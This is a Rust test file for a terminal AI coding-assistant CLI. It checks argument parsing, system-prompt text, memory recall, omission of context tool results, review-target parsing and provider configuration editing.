fn repo_worktree_setup_is_a_reserved_local_subcommand() {
    assert!(matches!(
        parse_launch_args(["ca", "repo", "info", "--output-format", "json"]).unwrap(),
        LaunchArgs::Repo(worktree_setup::RepoCli::Info { json: true })
    ));
    assert!(matches!(
        parse_launch_args(["ca", "repo", "status"]).unwrap(),
        LaunchArgs::Repo(worktree_setup::RepoCli::Status { json: false })
    ));
    assert!(matches!(
        parse_launch_args([
            "ca",
            "repo",
            "worktree-setup",
            "--name",
            "review",
            "--base",
            "main",
            "--output-format",
            "json"
        ])
        .unwrap(),
        LaunchArgs::Repo(worktree_setup::RepoCli::WorktreeSetup {
            name,
            base,
            json: true
        }) if name == "review" && base == "main"
    ));
}

#[test]
fn shell_integration_commands_are_reserved_only_without_prompt_override() {
    assert!(matches!(
        parse_launch_args(["ca", "shell-integration", "zsh"]).unwrap(),
        LaunchArgs::ShellIntegration(shell_integration::ShellIntegrationCli::PrintZsh)
    ));
    assert!(matches!(
        parse_launch_args(["ca", "install-shell-integration"]).unwrap(),
        LaunchArgs::ShellIntegration(shell_integration::ShellIntegrationCli::Install)
    ));
    assert!(matches!(
        parse_launch_args(["ca", "uninstall-shell-integration"]).unwrap(),
        LaunchArgs::ShellIntegration(shell_integration::ShellIntegrationCli::Uninstall)
    ));
    let LaunchArgs::Standard(cli) = parse_launch_args(["ca", "-p", "shell-integration"]).unwrap()
    else {
        panic!("-p must keep shell-integration as prompt text")
    };
    assert_eq!(cli.one_shot_prompt.as_deref(), Some("shell-integration"));
}

#[test]
fn cli_parser_accepts_fresh_workspace_and_repeatable_additional_roots() {
    let cli = parse_cli_args([
        "ca",
        "--workspace",
        "team",
        "--add-dir",
        "../shared",
        "--add-dir",
        "/tmp/reference",
        "review",
    ])
    .unwrap();
    assert_eq!(cli.workspace.as_deref(), Some("team"));
    assert_eq!(
        cli.add_dirs,
        [
            std::path::PathBuf::from("../shared"),
            std::path::PathBuf::from("/tmp/reference")
        ]
    );
    assert_eq!(cli.one_shot_prompt.as_deref(), Some("review"));
}

#[test]
fn workspace_launch_flags_conflict_with_every_resume_selector() {
    for args in [
        vec!["ca", "--workspace", "team", "--continue"],
        vec!["ca", "--workspace", "team", "--resume-list"],
        vec!["ca", "--workspace", "team", "--session", "ses_example"],
        vec!["ca", "--add-dir", "/tmp", "--continue"],
        vec!["ca", "--add-dir", "/tmp", "--resume-list"],
        vec!["ca", "--add-dir", "/tmp", "--session", "ses_example"],
    ] {
        let error = parse_cli_args(args).unwrap_err();
        assert_eq!(error.kind(), clap::error::ErrorKind::ArgumentConflict);
    }
}

#[test]
fn launch_workspace_resolves_catalog_precedence_and_deduplicates_cli_roots() {
    let temp = tempfile::tempdir().unwrap();
    let launch = temp.path().join("launch");
    let ambiguous = launch.join("team");
    let saved = temp.path().join("saved");
    let extra = temp.path().join("extra");
    std::fs::create_dir_all(&ambiguous).unwrap();
    std::fs::create_dir_all(&saved).unwrap();
    std::fs::create_dir_all(&extra).unwrap();
    let launch = std::fs::canonicalize(launch).unwrap();
    let saved = std::fs::canonicalize(saved).unwrap();
    let extra = std::fs::canonicalize(extra).unwrap();
    let paths = runtime::RuntimePaths::from_home(temp.path().join("home"));
    let profile = runtime::ActiveProfile::Named("work".into());
    let catalog =
        workspace_catalog::WorkspaceCatalogStore::new(paths.workspace_catalog_file(&profile));
    let saved_workspace = workspace::WorkspaceContext::from_primary(saved.clone(), saved.clone());
    catalog.save("team", &saved_workspace).unwrap();

    let cli = CliArgs {
        active_profile: profile,
        workspace: Some("team".into()),
        add_dirs: vec![extra.clone(), extra.clone()],
        ..CliArgs::default()
    };
    let resolved = resolve_launch_workspace(&cli, &paths, &launch).unwrap();
    assert_eq!(resolved.primary().unwrap().path, saved);
    assert_eq!(resolved.roots().len(), 2);
    assert_eq!(resolved.roots()[1].path, extra);

    let explicit = CliArgs {
        workspace: Some("./team".into()),
        ..cli
    };
    assert_eq!(
        resolve_launch_workspace(&explicit, &paths, &launch)
            .unwrap()
            .primary()
            .unwrap()
            .path,
        std::fs::canonicalize(ambiguous).unwrap()
    );
}

#[test]
fn cli_parser_preserves_tool_filters_and_positional_inputs_in_either_order() {
    for args in [
        vec![
            "ca",
            "--tools",
            "WRITE_FILE,read_file",
            "--include-tools",
            "search_files",
            "--exclude-tools",
            "write_file",
            "review",
            "this",
            "@Cargo.toml",
        ],
        vec![
            "ca",
            "review",
            "this",
            "@Cargo.toml",
            "--tools",
            "WRITE_FILE,read_file",
            "--include-tools",
            "search_files",
            "--exclude-tools",
            "write_file",
        ],
    ] {
        let cli = parse_cli_args(args).unwrap();
        let resolved = tool_selection::resolve_tools(
            agent::registry::ToolRegistry::builtins(),
            agent::registry::ToolProfile::Main,
            &cli.tool_policy,
            &tool_selection::ToolSelectionConstraints::default(),
        )
        .unwrap();
        let names = resolved
            .definitions()
            .iter()
            .map(|definition| definition.function.name.as_str())
            .collect::<Vec<_>>();
        assert_eq!(names, ["read_file", "search_files"]);
        assert_eq!(cli.one_shot_prompt.as_deref(), Some("review this"));
        assert_eq!(cli.file_mentions, ["Cargo.toml"]);
    }
}

#[test]
fn cli_parser_accepts_repeated_filters_and_rejects_matcher_syntax() {
    let cli = parse_cli_args([
        "ca",
        "--tools",
        "read_file",
        "--tools",
        "search_files",
        "--prompt",
        "inspect",
    ])
    .unwrap();
    let resolved = tool_selection::resolve_tools(
        agent::registry::ToolRegistry::builtins(),
        agent::registry::ToolProfile::Main,
        &cli.tool_policy,
        &tool_selection::ToolSelectionConstraints::default(),
    )
    .unwrap();
    assert_eq!(resolved.definitions().len(), 2);

    let error = parse_cli_args([
        "ca",
        "--tools",
        "run_command(cargo test)",
        "--prompt",
        "inspect",
    ])
    .unwrap_err();
    assert_eq!(error.kind(), clap::error::ErrorKind::InvalidValue);
}

#[test]
fn cli_parser_rejects_new_session_id_with_resume_paths() {
    let fresh = uuid::Uuid::new_v4().to_string();
    for args in [
        vec![
            "ca",
            "--new-session-id",
            fresh.as_str(),
            "--continue",
            "-p",
            "hi",
        ],
        vec![
            "ca",
            "--new-session-id",
            fresh.as_str(),
            "--session",
            "ses_old",
            "-p",
            "hi",
        ],
        vec![
            "ca",
            "--new-session-id",
            fresh.as_str(),
            "--no-session",
            "-p",
            "hi",
        ],
    ] {
        let error = parse_cli_args(args).unwrap_err();
        let message = error.to_string();
        assert!(
            message.contains("--new-session-id"),
            "unexpected message: {message}"
        );
    }
    // Fresh persistent id alone is accepted at parse time.
    let parsed = parse_cli_args(["ca", "--new-session-id", fresh.as_str(), "-p", "hi"]).unwrap();
    assert_eq!(
        parsed.new_session_id,
        Some(uuid::Uuid::parse_str(&fresh).unwrap())
    );
    assert!(!parsed.no_session);
}

#[test]
fn cli_parser_rejects_no_session_with_every_resume_path() {
    for args in [
        vec!["ca", "--no-session", "--continue"],
        vec!["ca", "--no-session", "--resume-list"],
        vec!["ca", "--no-session", "--session", "saved-id"],
    ] {
        let error = parse_cli_args(args).unwrap_err();
        assert_eq!(error.kind(), clap::error::ErrorKind::ArgumentConflict);
    }
}

#[test]
fn cli_parser_validates_profiles_and_protects_bare_and_test_modes() {
    assert_eq!(
        parse_cli_args(["ca", "--profile", "default", "prompt"])
            .unwrap()
            .active_profile,
        runtime::ActiveProfile::Default
    );
    assert_eq!(
        parse_cli_args(["ca", "--profile", "bare", "prompt"])
            .unwrap()
            .active_profile,
        runtime::ActiveProfile::Bare
    );
    for args in [
        vec!["ca", "--profile", "../escape", "prompt"],
        vec!["ca", "--profile", "bare", "--resume-list"],
        vec!["ca", "--profile", "bare", "--skill", "rust", "prompt"],
        vec!["ca", "--profile", "work", "--test", "tests/basic.ca"],
    ] {
        assert!(parse_cli_args(args).is_err());
    }
}

#[test]
fn system_prompt_parts_preserve_exact_provider_text() {
    let temp = tempfile::tempdir().unwrap();
    let cwd = temp.path().to_string_lossy();
    let rendered = build_system_prompt_parts(&cwd, true, None).render();
    let expected = format!(
            "You are a coding assistant in a terminal CLI. Only use tools when the user explicitly asks about files, code, or commands. For general questions, just answer directly — do NOT call any tools. For repository work, identify likely symbols before reading whole files. Batch independent read-only searches and reads in one tool turn; prefer target symbols and narrow line ranges, and use condensed error context before requesting raw logs. For remote work, combine related sequential SSH commands into one ssh_operation call using commands or one compound command; do not issue a separate ssh_operation for each small step. Working directory: {cwd}. Platform: {}.\n\nYou are in PLAN mode. Use plan_workflow for requested cross-provider planning, review, revision, or plan-and-implement sequences; list_agent_routes discovers exact configured routes. Only include implementation when the initiating user request asks for it. The host supplies read-only planning agents and saves every handoff before advancing. After queuing a workflow action, finish your reply so the host can run it. Use `read_file`, `list_dir`, `search_files`, `glob`, `read_pdf`, `view_image`, and `run_command` to inspect before proposing. Do not write, edit, delete, or change a live system; put the review draft in `propose_plan`. Do not call MCP or generic subagent tools directly. Use `propose_plan` only when a plan is ready for user review, with a readable Markdown body, concrete ordered tasks, and the supplied current revision. Questions and discussion are ordinary replies, not plan proposals. The host presents Execute, View plan, Revise, and Dismiss controls. After proposing, keep the final reply brief without repeating the plan or inventing keyboard instructions. Execute starts a fresh current-agent turn; graph configuration is optional and only needed for explicitly requested graph execution. After `propose_plan` returns stable task IDs, you may use `configure_agent_graph` to define dependencies, serialized workspace lanes, explicit cross-lane handoffs, narrow grants, existing worktree assignments, attempt limits, host-verifiable artifact or closed-command evidence, and one finite graph budget. A budget requires either a positive USD ceiling or an explicit unpriced-route decision with a physical-request cap. Assistant output alone is never authoritative. The user alone approves, starts, reviews, retries, pauses, or cancels execution.",
            display_platform(std::env::consts::OS)
        );

    assert_eq!(rendered.as_bytes(), expected.as_bytes());

    let disabled = build_system_prompt_parts_with_memory(&cwd, true, None, "").render();
    assert_eq!(disabled.as_bytes(), expected.as_bytes());
}

#[test]
fn ask_mode_guidance_is_shared_by_preview_and_provider_prompts() {
    let mut parts = build_system_prompt_parts("/workspace/ca", false, None);
    apply_agent_mode_guidance(&mut parts, &AgentMode::Ask);
    assert!(parts.render().ends_with(ASK_MODE_GUIDANCE));
    assert!(parts.render_session_epoch().contains("ASK mode"));

    let mut agent = build_system_prompt_parts("/workspace/ca", false, None);
    apply_agent_mode_guidance(&mut agent, &AgentMode::Agent);
    assert!(!agent.render().contains("ASK mode"));
}

#[test]
fn system_prompt_uses_readable_platform_names() {
    assert_eq!(display_platform("freebsd"), "FreeBSD");
    assert_eq!(display_platform("linux"), "Linux");
    assert_eq!(display_platform("macos"), "macOS");
    assert_eq!(display_platform("openbsd"), "openbsd");
}

#[test]
fn provider_prompt_discovers_skills_without_preloading_unrelated_catalogs() {
    let temp = tempfile::tempdir().unwrap();
    let root = temp.path().join("skills");
    for index in 0..40 {
        let directory = root.join(format!("unrelated-{index}"));
        std::fs::create_dir_all(&directory).unwrap();
        std::fs::write(directory.join("SKILL.md"), format!(
                "---\nname: unrelated-{index}\ndescription: UNRELATED_CATALOG_TOPIC_{index} detailed background guidance\n---\nUNRELATED_SKILL_BODY_{index}"
            )).unwrap();
    }
    let mut registry = skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(root.clone()),
            project_boundary: Some(root),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    );
    assert_eq!(registry.entries().count(), 40);
    let old_catalog_bytes = registry.catalog_prompt().len();
    let parts = build_system_prompt_parts_with_memory(
        &temp.path().to_string_lossy(),
        false,
        Some(&registry),
        "",
    );
    let initial = parts.render();
    assert!(initial.contains("skill_search"));
    assert!(initial.contains("memory_search"));
    assert!(!initial.contains("UNRELATED_CATALOG_TOPIC_"));
    assert!(!initial.contains("UNRELATED_SKILL_BODY_"));
    assert!(parts.skills.len() < old_catalog_bytes / 2);
    registry.activate_exact("unrelated-39").unwrap();
    let explicit = build_system_prompt_parts_with_memory(
        &temp.path().to_string_lossy(),
        false,
        Some(&registry),
        "",
    )
    .render();
    assert!(explicit.contains("UNRELATED_SKILL_BODY_39"));
    assert!(!explicit.contains("UNRELATED_SKILL_BODY_38"));
}

#[test]
fn enabled_memory_is_a_tagged_stale_instruction_component() {
    let temp = tempfile::tempdir().unwrap();
    let cwd = temp.path().to_string_lossy();
    let record = memory::MemoryRecord::new(
        memory::MemoryScope::User,
        memory::MemoryKind::UserPreference,
        "Prefer focused validation before broad gates.",
        memory::MemoryProvenance::Manual,
    )
    .unwrap();
    let recall = memory::MemoryRecall::from_records(true, false, &[record], &[])
        .render_for_query("focused validation");
    let parts = build_system_prompt_parts_with_memory(&cwd, false, None, &recall);
    let rendered = parts.render();
    assert!(rendered.contains("## Recalled Memory"));
    assert!(rendered.contains("may be stale; reverify paths, versions, and facts"));
    assert!(rendered.contains("Prefer focused validation before broad gates."));
    assert!(!parts
        .render_session_epoch()
        .contains("Prefer focused validation before broad gates."));
    assert!(parts
        .render_logical_turn()
        .contains("Prefer focused validation before broad gates."));
    assert!(parts.instruction_tokens(context::TokenEstimator::generic()) > 0);
}

#[test]
fn memory_mutation_worker_persists_then_rebuilds_process_recall() {
    let temp = tempfile::tempdir().unwrap();
    let paths = runtime::RuntimePaths::from_home(temp.path());
    let config_path = paths.config_file.clone();
    let store = ConfigStore::new(&config_path);
    let mut config = store.load().unwrap();
    config.memory.user.recall = true;

    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.memory_manager_generation = 7;
    state.user_memory_store =
        Some(memory::MemoryStore::user(&paths, &runtime::ActiveProfile::Default, true).unwrap());
    state.memory_manager = Some(crate::app::MemoryManagerState {
        filter: String::new(),
        selected_idx: 0,
        view: crate::app::MemoryManagerView::User,
        editor: None,
        confirmation: None,
        busy: true,
        writes_enabled: true,
        user_recall: true,
        user_generation: false,
        workspace_recall: false,
        workspace_generation: false,
        generation: 7,
        error: None,
        notice: None,
    });
    let request = memory_mutation_request(
        &state,
        &store,
        tui::commands::InputAction::SaveMemoryRecord {
            id: None,
            scope: memory::MemoryScope::User,
            kind: memory::MemoryKind::UserPreference,
            text: "Prefer focused validation.".into(),
        },
    );
    let result = perform_memory_mutation(request);
    apply_memory_mutation_result(&mut state, &mut config, result);

    assert_eq!(state.user_memory_records.len(), 1);
    assert!(state
        .memory_recall
        .render()
        .contains("Prefer focused validation."));
    assert_eq!(
        state.memory_manager.as_ref().unwrap().notice.as_deref(),
        Some("Memory entry saved")
    );
    assert_eq!(
        state
            .user_memory_store
            .as_ref()
            .unwrap()
            .load()
            .unwrap()
            .len(),
        1
    );
}

#[test]
fn context_preview_is_complete_and_sanitizes_checkpoint_summary() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = tempfile::tempdir()
        .unwrap()
        .path()
        .to_string_lossy()
        .into_owned();
    state.messages = vec![Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "hello".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }];
    state.context_checkpoint = Some(context::ContextCheckpoint {
        user_quotes_authored: true,
        format_version: 1,
        through_message_count: 0,
        summary: "safe\u{1b}[31mred".into(),
        created_at: chrono::Utc::now(),
        source_tokens: 0,
        source_sha256: None,
        anchors: Vec::new(),
        user_quotes: Vec::new(),
        recall_pointer: None,
    });

    let rendered = context_dashboard(&state, &CaConfig::default());

    assert!(rendered.contains("Instructions:"));
    assert!(rendered.contains("Built-in tools:"));
    assert!(rendered.contains("Estimate source: preview"));
    assert!(rendered.contains("Estimator: generic conservative local estimate"));
    assert!(!rendered.contains('\u{1b}'));
}

#[test]
fn context_overview_reports_latest_foreground_speed_and_honest_status_sections() {
    let root = tempfile::tempdir().unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = root.path().to_string_lossy().into_owned();
    state.workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    state.current_model = Some(ModelInfo {
        id: "coder".into(),
        provider: "local".into(),
        display_name: "Coder".into(),
    });
    let handle =
        state
            .usage_ledger
            .lock()
            .unwrap()
            .begin(usage::UsageKind::MainTurn, "local", "coder");
    assert!(state
        .usage_ledger
        .lock()
        .unwrap()
        .finish_with_generation_duration(
            handle,
            Some(agent::stream::UsageInfo {
                prompt_tokens: 80,
                completion_tokens: 20,
                total_tokens: 100,
                cached_prompt_tokens: None,
                cache_write_tokens: None,
                reasoning_tokens: None,
                response_metadata: None,
                cache_usage_override: None,
            }),
            usage::UsageOutcome::Completed,
            Some(std::time::Duration::from_secs(2)),
        ));
    state
        .work_state
        .lock()
        .unwrap()
        .apply_model_mutation(work::WorkMutation::Propose {
            body: None,
            expected_revision: 0,
            title: "TUI work".into(),
            tasks: vec!["Render overview".into()],
        })
        .unwrap();
    let rendered = context_dashboard(&state, &CaConfig::default());

    assert!(rendered.contains("This sitting"));
    assert!(rendered.contains("Output speed: 10.0 tokens/s"));
    assert!(rendered.contains("Cost: unknown"));
    assert!(rendered.contains("Working directory:"));
    assert!(rendered.contains("No enabled servers"));
    assert!(rendered.contains("Pending 1"));
    assert!(rendered.contains("/tasks to inspect or manage"));
}

fn context_command_fixture() -> (
    tempfile::TempDir,
    ConfigStore,
    CaConfig,
    session::SessionStore,
    AppState,
) {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# context omit test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = temp.path().to_string_lossy().into_owned();
    (temp, config_store, config, sessions, state)
}

fn session_tool_turn(id: &str, output: Option<&str>) -> Message {
    Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: id.into(),
            name: "read_file".into(),
            arguments: "{}".into(),
            status: if output.is_some() {
                ToolStatus::Done
            } else {
                ToolStatus::Running
            },
            output: output.map(str::to_string),
            started_at: None,
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }
}

fn run_context_command(
    state: &mut AppState,
    sessions: &session::SessionStore,
    config: &CaConfig,
    store: &ConfigStore,
    args: &str,
) {
    execute_command_action(
        state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Context,
            args: args.into(),
        },
        sessions,
        config,
        store,
    );
}

#[test]
fn context_without_args_keeps_the_existing_dashboard() {
    let (_temp, store, config, sessions, mut state) = context_command_fixture();
    let before = context_dashboard(&state, &config);
    run_context_command(&mut state, &sessions, &config, &store, "");
    assert!(state.pager_open);
    assert_eq!(state.pager_content, before);
    assert!(!before.contains("Omitted tool results"));
    assert!(command_help_text()
        .contains("/context [omit <tool-call-id>|restore <tool-call-id>|omitted]"));
}

#[test]
fn context_omit_restore_and_list_are_reversible_and_leave_history() {
    let (_temp, store, config, sessions, mut state) = context_command_fixture();
    state.messages = vec![
        session_tool_turn("old", Some("secret-old-body")),
        session_tool_turn("latest", Some("latest-body")),
    ];
    let canonical = state.messages.clone();
    run_context_command(&mut state, &sessions, &config, &store, "omit old");
    assert_eq!(
        state.status_message.as_deref(),
        Some(
            "Omitted tool result old from future requests. Full output remains in session history."
        )
    );
    assert!(state.omitted_tool_call_ids.contains("old"));
    assert_eq!(state.messages, canonical);
    run_context_command(&mut state, &sessions, &config, &store, "omitted");
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("- old (read_file)"));
    let dashboard = context_dashboard(&state, &config);
    assert!(dashboard.contains("Omitted tool results: 1"));
    let omitted = state.omitted_tool_call_ids.clone();
    let mut request = agent::AgentClient::build_messages(None, &state.messages, None, &[]).unwrap();
    let prepared = request::PreparedModelRequest::new_with_omissions(
        request::RequestKind::MainTurn,
        "local",
        "model",
        request.clone(),
        Vec::new(),
        Default::default(),
        &omitted,
    );
    let old = prepared
        .messages
        .iter()
        .find(|message| message.tool_call_id.as_deref() == Some("old"))
        .unwrap();
    assert_eq!(
        old.content.as_str(),
        Some(context_pruning::omitted_tool_result_marker("old").as_str())
    );
    assert_eq!(
        prepared
            .messages
            .iter()
            .find(|message| message.tool_call_id.as_deref() == Some("latest"))
            .unwrap()
            .content
            .as_str(),
        Some("latest-body")
    );
    let wire = agent::provider::chat_completions_json_for_test(&prepared).to_string();
    assert!(wire.contains("omitted from this request at your request"));
    assert!(!wire.contains("secret-old-body"));
    run_context_command(&mut state, &sessions, &config, &store, "restore old");
    assert!(state.omitted_tool_call_ids.is_empty());
    request = agent::AgentClient::build_messages(None, &state.messages, None, &[]).unwrap();
    let restored = request::PreparedModelRequest::new_with_omissions(
        request::RequestKind::MainTurn,
        "local",
        "model",
        request,
        Vec::new(),
        Default::default(),
        &state.omitted_tool_call_ids,
    );
    assert_eq!(
        restored
            .messages
            .iter()
            .find(|message| message.tool_call_id.as_deref() == Some("old"))
            .unwrap()
            .content
            .as_str(),
        Some("secret-old-body")
    );
    assert_eq!(state.messages, canonical);
}

#[test]
fn context_omit_rejects_unknown_latest_and_incomplete_ids() {
    let (_temp, store, config, sessions, mut state) = context_command_fixture();
    state.messages = vec![
        session_tool_turn("old", Some("old-body")),
        session_tool_turn("latest", Some("latest-body")),
    ];
    run_context_command(&mut state, &sessions, &config, &store, "omit missing");
    assert_eq!(
        state.status_message.as_deref(),
        Some("No tool result with id missing in this session.")
    );
    run_context_command(&mut state, &sessions, &config, &store, "omit latest");
    assert_eq!(
        state.status_message.as_deref(),
        Some("Tool result latest is in the latest tool batch and cannot be omitted.")
    );
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![
            ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "done".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Done,
                output: Some("partial".into()),
                started_at: None,
            },
            ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "pending".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Running,
                output: None,
                started_at: None,
            },
        ]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    run_context_command(&mut state, &sessions, &config, &store, "omit done");
    assert_eq!(
        state.status_message.as_deref(),
        Some("Tool result done is in an incomplete tool batch and cannot be omitted.")
    );
    assert!(state.omitted_tool_call_ids.is_empty());
}

#[test]
fn context_omit_bound_is_enforced_and_new_or_switch_clears_omissions() {
    let (_temp, store, config, sessions, mut state) = context_command_fixture();
    state.messages = vec![
        session_tool_turn("old", Some("old-body")),
        session_tool_turn("latest", Some("latest-body")),
    ];
    for index in 0..context_pruning::OMITTED_TOOL_RESULT_LIMIT {
        state
            .omitted_tool_call_ids
            .insert(format!("filler-{index}"));
    }
    run_context_command(&mut state, &sessions, &config, &store, "omit old");
    assert_eq!(
        state.status_message.as_deref(),
        Some("At most 256 tool results can be omitted in this session.")
    );
    state.omitted_tool_call_ids.clear();
    run_context_command(&mut state, &sessions, &config, &store, "omit old");
    assert!(state.omitted_tool_call_ids.contains("old"));
    state.current_session = Some(current_session_snapshot(&state));
    assert!(finish_new_session_for_test(&mut state, &sessions));
    assert!(state.omitted_tool_call_ids.is_empty());

    state.messages = vec![
        session_tool_turn("old", Some("old-body")),
        session_tool_turn("latest", Some("latest-body")),
    ];
    run_context_command(&mut state, &sessions, &config, &store, "omit old");
    let first = save_current_session(&mut state, &sessions).unwrap();
    let mut other = session::SessionV2::new("", &state.cwd, "local", "model", Vec::new());
    sessions.save(&mut other).unwrap();
    apply_loaded_session(&mut state, sessions.load(&other.id.to_string()).unwrap());
    assert!(state.omitted_tool_call_ids.is_empty());
    apply_loaded_session(&mut state, sessions.load(&first.to_string()).unwrap());
    assert!(state.omitted_tool_call_ids.is_empty());
}

#[test]
fn model_cannot_invoke_context_omit_restore_or_omitted() {
    let registry = agent::registry::ToolRegistry::builtins();
    for name in ["context", "omit", "restore", "omitted", "/context"] {
        assert!(
            registry.get(name).is_none(),
            "{name} must not be a model tool"
        );
    }
    let (_temp, store, config, sessions, mut state) = context_command_fixture();
    state.messages = vec![
        session_tool_turn("old", Some("old-body")),
        session_tool_turn("latest", Some("latest-body")),
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "/context omit old".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    assert!(state.omitted_tool_call_ids.is_empty());
    assert_eq!(state.messages.last().unwrap().content, "/context omit old");
    run_context_command(&mut state, &sessions, &config, &store, "omit old");
    assert!(state.omitted_tool_call_ids.contains("old"));
}

#[test]
fn review_target_parser_is_explicit_and_rejects_ambiguous_input() {
    assert_eq!(
        parse_review_target("").unwrap(),
        changes::ReviewTarget::Working
    );
    assert_eq!(
        parse_review_target("base main").unwrap(),
        changes::ReviewTarget::Base("main".into())
    );
    assert_eq!(
        parse_review_target("commit abcdef0").unwrap(),
        changes::ReviewTarget::Commit("abcdef0".into())
    );
    assert_eq!(
        parse_review_target("custom focus on races").unwrap(),
        changes::ReviewTarget::Custom("focus on races".into())
    );
    assert!(parse_review_target("main").is_err());
    assert!(parse_review_target("base ").is_err());
    assert_eq!(
        parse_review_request("converge").unwrap(),
        ParsedReviewRequest::Converge {
            target: changes::ReviewTarget::Working,
            acknowledge_unpriced: false,
        }
    );
    assert_eq!(
        parse_review_request("converge --ack-unpriced base main").unwrap(),
        ParsedReviewRequest::Converge {
            target: changes::ReviewTarget::Base("main".into()),
            acknowledge_unpriced: true,
        }
    );
    assert!(parse_review_request("converge base").is_err());
}

#[test]
fn walkthrough_target_parser_excludes_custom_and_ambiguous_inputs() {
    assert_eq!(
        parse_walkthrough_target("").unwrap(),
        changes::ReviewTarget::Working
    );
    assert_eq!(
        parse_walkthrough_target("base main").unwrap(),
        changes::ReviewTarget::Base("main".into())
    );
    assert_eq!(
        parse_walkthrough_target("commit abcdef0").unwrap(),
        changes::ReviewTarget::Commit("abcdef0".into())
    );
    assert!(parse_walkthrough_target("custom focus").is_err());
    assert!(parse_walkthrough_target("main").is_err());
    assert!(parse_walkthrough_target("base ").is_err());
}

#[test]
fn review_provider_configuration_is_explicit_and_fails_closed() {
    let state = AppState::new(crate::context::ShellHistory::in_memory());
    let mut config = CaConfig::default();
    config.review.provider = Some("missing".into());
    assert!(resolve_review_provider(&state, &config)
        .unwrap_err()
        .contains("not configured"));

    config.providers.insert(
        "reviewer".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: "test".into(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["review-model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    );
    config.review.provider = Some("reviewer".into());
    config.review.model = None;
    let (_, _, model) = resolve_review_provider(&state, &config).unwrap();
    assert_eq!(model, "review-model");
}

#[test]
fn provider_editor_action_saves_refreshes_and_selects_without_user_state() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.test]
base_url = "https://example.invalid/v1"
api_key = "${EDITOR_TEST_KEY}"
models = ["old"]

[defaults]
provider = "test"
model = "old"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.model_list = tui::input::build_model_list(&config.providers);
    let existing_model = state.model_list[0].clone();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::EditModel(existing_model),
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    let editor = state.provider_editor.as_ref().unwrap();
    assert_eq!(editor.draft.base_url, "https://example.invalid/v1");
    assert_eq!(editor.mode, crate::app::ProviderEditorMode::EditModel);
    assert_eq!(editor.draft.api_key_env, "EDITOR_TEST_KEY");
    assert_eq!(editor.field, crate::app::ProviderEditorField::Model);
    assert_eq!(editor.cursor, "old".len());

    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(crate::app::ProviderModelDraft {
            google: None,
            original_model: Some("old".into()),
            provider: "bad provider".into(),
            base_url: "https://new.example.invalid/v1".into(),
            api_key_env: String::new(),
            model: "new".into(),
        }),
        &session_store,
        &mut config,
        &config_store,
    );
    assert!(state
        .provider_editor
        .as_ref()
        .unwrap()
        .error
        .as_deref()
        .is_some_and(|error| error.contains("provider must use")));

    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(crate::app::ProviderModelDraft {
            google: None,
            original_model: Some("old".into()),
            provider: "test".into(),
            base_url: "https://new.example.invalid/v1".into(),
            api_key_env: String::new(),
            model: "new".into(),
        }),
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(state.provider_editor.is_none());
    assert_eq!(state.current_model.as_ref().unwrap().id, "new");
    assert_eq!(state.model_list[0].id, "new");
    assert_eq!(config.defaults.model, "new");
    assert_eq!(state.status_message.as_deref(), Some("Updated test/new"));
    let raw = std::fs::read_to_string(config_path).unwrap();
    assert!(raw.contains("${EDITOR_TEST_KEY}"));
}

#[test]
fn provider_command_opens_safe_filtered_manager_with_current_provider_first() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.alpha]
base_url = "https://alpha.invalid/v1"
api_key = "literal-secret-that-must-stay-hidden"
models = []

[providers.zeta]
base_url = "https://zeta.invalid/v1"
api_key = "${ZETA_KEY}"
models = ["current"]

[defaults]
provider = "zeta"
model = "current"
"#,
    )
    .unwrap();
